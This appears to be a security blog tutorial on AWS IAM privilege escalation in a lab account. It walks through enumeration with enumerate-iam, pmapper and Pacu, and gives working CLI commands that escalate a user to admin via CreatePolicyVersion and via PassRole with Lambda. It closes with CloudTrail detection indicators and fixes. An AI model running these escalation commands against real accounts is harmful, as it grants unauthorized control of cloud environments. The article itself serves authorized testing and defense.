---
title: "AWS IAM Privilege Escalation — Abusing Misconfigured Policies"
date: 2026-12-31
description: "How an authorized assessor finds and exploits AWS IAM privilege-escalation paths (iam:CreatePolicyVersion, iam:PassRole, sts:AssumeRole) in a lab account, and above all how the defense team closes those paths for good."
category: cloud
os: [all]
difficulty: hard
mitre_tactic: TA0004
mitre_technique: T1098
tags: [aws, iam, cloud, privesc, passrole, pacu, blue-team]
status: published
lang: en
lang_original: pt
titleEn: "AWS IAM Privilege Escalation — Abusing Misconfigured Policies"
descriptionEn: "How an authorized assessor finds and exploits AWS IAM privilege-escalation paths in a lab account, and how the defense team closes them."
readingTime: 11
---

<div class="callout callout-danger">
  <div class="callout-title">☠ AUTHORIZED USE ONLY</div>
  <div class="callout-body">
    The techniques below must only be run in AWS accounts owned by your own organization, or with formal written authorization. Enumerating or abusing permissions in third-party accounts is a crime. All names, ARNs and credentials in this article are fictional (EXEMPLO suffix) and the examples use an isolated lab account.
  </div>
</div>

## What is IAM privilege escalation?

In AWS you rarely "exploit" IAM — you abuse it. The service does exactly what the policy says; the problem is that policies routinely grant permissions that, when chained together, let a low-privilege identity rewrite its own permissions or assume a far more powerful role. The pioneering work by Rhino Security Labs catalogued more than twenty such combinations, all public and well documented.

In MITRE ATT&CK terms this maps to `T1098 — Account Manipulation`, under the Privilege Escalation tactic (`TA0004`). The goal here is to show how an authorized assessor maps these paths in a lab account and, above all, how the defense team eliminates them.

## Lab Setup

Build everything in a test AWS account, away from production. Create a deliberately misconfigured user (`victima-exemplo`) and never point anything at resources that aren't yours.

- A sandbox AWS account with admin access only so you can build the scenario.
- AWS CLI v2 configured with a lab profile.
- A low-privilege user with an "almost harmless" policy to serve as the starting point.

```bash
# Isolated lab profile
aws configure --profile lab-exemplo

# Create the low-privilege "victim" user
aws iam create-user --user-name victima-exemplo --profile lab-exemplo
aws iam create-access-key --user-name victima-exemplo --profile lab-exemplo
# Store the EXEMPLO AccessKeyId/SecretAccessKey in a separate profile: lab-victima
```

The policy granted to the user looks modest, but contains one dangerous permission (`iam:CreatePolicyVersion`):

```json
{
  "Version": "2012-10-17",
  "Statement": [{
    "Effect": "Allow",
    "Action": ["iam:CreatePolicyVersion", "iam:ListAttachedUserPolicies"],
    "Resource": "*"
  }]
}
```

## Step 1 — Enumerate the current identity's permissions

Every assessor's first question is: *what can this credential do?* Start by confirming who you are and which policies are attached.

```bash
# Who is this credential?
aws sts get-caller-identity --profile lab-victima

# Which managed policies are attached to the user?
aws iam list-attached-user-policies \
  --user-name victima-exemplo --profile lab-victima
```

To automate the inventory of real permissions (including those denied for lack of access), the community uses `enumerate-iam`, which tests thousands of read-only calls and reveals the available surface:

```bash
# Public tool — read-only, point it only at your own account
python3 enumerate-iam.py \
  --access-key AKIAEXEMPLO0000000000 \
  --secret-key EXEMPLOsecretKeyFicticia000000000000000000
```

## Step 2 — Identify the escalation paths

With the permissions in hand, look for the combinations Rhino Security Labs documented. Posture tools map this automatically. `pmapper` builds a graph of identities and computes who can reach admin:

```bash
# Build the account graph and query escalation paths
pmapper --profile lab-exemplo graph create
pmapper --profile lab-exemplo query \
  "preset privesc victima-exemplo"
```

The most common dangerous permissions include:

| Permission | Abuse | Prerequisite |
|---|---|---|
| `iam:CreatePolicyVersion` | Rewrite a policy to `"*":"*"` | Managed policy attached |
| `iam:PassRole` + `lambda:CreateFunction` | Run code with a privileged role | Role assumable by lambda |
| `iam:AttachUserPolicy` | Attach `AdministratorAccess` to yourself | — |
| `sts:AssumeRole` | Assume a role with a weak trust policy | Permissive trust policy |

## Step 3 — Abusing `iam:CreatePolicyVersion`

This is the cleanest path. The `CreatePolicyVersion` API lets you publish a new version of a policy *already attached* to your own user — and, with `--set-as-default`, make it active. You simply rewrite the policy to grant everything.

```bash
# New version granting full access — a didactic example of how NOT to leave an account
cat > admin-exemplo.json <<'EOF'
{
  "Version": "2012-10-17",
  "Statement": [{ "Effect": "Allow", "Action": "*", "Resource": "*" }]
}
EOF

aws iam create-policy-version \
  --policy-arn arn:aws:iam::111122223333:policy/victima-policy-EXEMPLO \
  --policy-document file://admin-exemplo.json \
  --set-as-default \
  --profile lab-victima
```

From here, the credential that could only create policy versions becomes an account administrator. In a real assessment, document the finding with a benign call (for example, `aws iam list-users`) and do **not** create new resources.

## Step 4 — Abusing `iam:PassRole` + Lambda

When the user can pass a role to a service and create a Lambda function, it runs code *with that role's privileges* — even without holding the permissions directly.

```bash
# Create a function that assumes the privileged role and returns temporary credentials
aws lambda create-function \
  --function-name escala-exemplo \
  --runtime python3.12 --handler index.handler \
  --role arn:aws:iam::111122223333:role/lambda-admin-role-EXEMPLO \
  --zip-file fileb://payload.zip \
  --profile lab-victima
```

<div class="callout callout-info">
  <div class="callout-title">ℹ INFO</div>
  <div class="callout-body">
    In an authorized engagement, stop at the proof of concept. Demonstrating that the role <em>can</em> be assumed already proves the path; there is no need to use the privileges to touch real organizational data.
  </div>
</div>

To orchestrate enumeration and exploitation in a structured way, the `Pacu` framework (Rhino Security Labs) bundles modules such as `iam__enum_permissions` and `iam__privesc_scan`, always pointed only at authorized accounts:

```bash
# AWS pentest framework — own/authorized accounts only
pacu
# > import_keys lab-victima
# > run iam__enum_permissions
# > run iam__privesc_scan
```

## Detection & Mitigation

Blue-team view — how to see and close these paths before they become an incident.

| Indicator / Signal | Source | Fix |
|---|---|---|
| `CreatePolicyVersion` with `--set-as-default` | CloudTrail `eventName=CreatePolicyVersion` | Remove the permission; manage versioned policies via IaC |
| `PassRole` to an admin role | CloudTrail + IAM Access Analyzer | Restrict `iam:PassRole` with a `Condition` (specific role) |
| `AttachUserPolicy` of `AdministratorAccess` | CloudTrail `eventName=AttachUserPolicy` | Deny via SCP; require approval |
| Unexpected `AssumeRole` | CloudTrail `eventName=AssumeRole` | Harden trust policies; `sts:ExternalId` |
| Mass enumeration (`enumerate-iam`) | CloudTrail `AccessDenied` at volume | Alert on `AccessDenied` spikes per identity |

Essential fixes, in priority order:

```bash
# 1) Restrict iam:PassRole to a specific role, never "*"
cat > passrole-restrito.json <<'EOF'
{
  "Version": "2012-10-17",
  "Statement": [{
    "Effect": "Allow",
    "Action": "iam:PassRole",
    "Resource": "arn:aws:iam::111122223333:role/app-role-especifica-EXEMPLO",
    "Condition": { "StringEquals": { "iam:PassedToService": "lambda.amazonaws.com" } }
  }]
}
EOF

# 2) Block escalation actions across the whole org via SCP
#    (e.g. deny iam:CreatePolicyVersion and iam:AttachUserPolicy outside an admin role)
```

Additional best practices: adopt **least privilege** reviewed through IaC (Terraform/CloudFormation), enable the **IAM Access Analyzer** to find excessive access and open trust policies, apply **SCPs** that deny IAM self-manipulation actions, require **permission boundaries** on application identities, and centralize **CloudTrail** with alerts on the sensitive APIs listed above.

## Summary

| Phase | Goal |
|---|---|
| Enumeration | Discover what the current credential can do |
| Mapping | Identify privesc paths (`pmapper`, Rhino DB) |
| Exploitation | Prove the path (`CreatePolicyVersion`, `PassRole`) |
| Documentation | Record benign evidence, without touching data |
| Mitigation | Conditional `PassRole`, SCPs, boundaries, Access Analyzer |
| Retest | Confirm the path no longer works |

Most IAM escalations are born from a single dangerous permission left behind in a "temporary" policy. Treating IAM as auditable code — with least privilege, Access Analyzer and continuous review — eliminates the entire class of problem before it becomes a path to admin.

<div class="callout callout-danger">
  <div class="callout-title">☠ Legal Notice</div>
  <div class="callout-body">
    This material is educational and defensive. Enumerating or abusing permissions in AWS accounts that do not belong to you, without formal authorization, is illegal in most jurisdictions. Use only in your own environments or in security engagements with a defined contract and scope.
  </div>
</div>
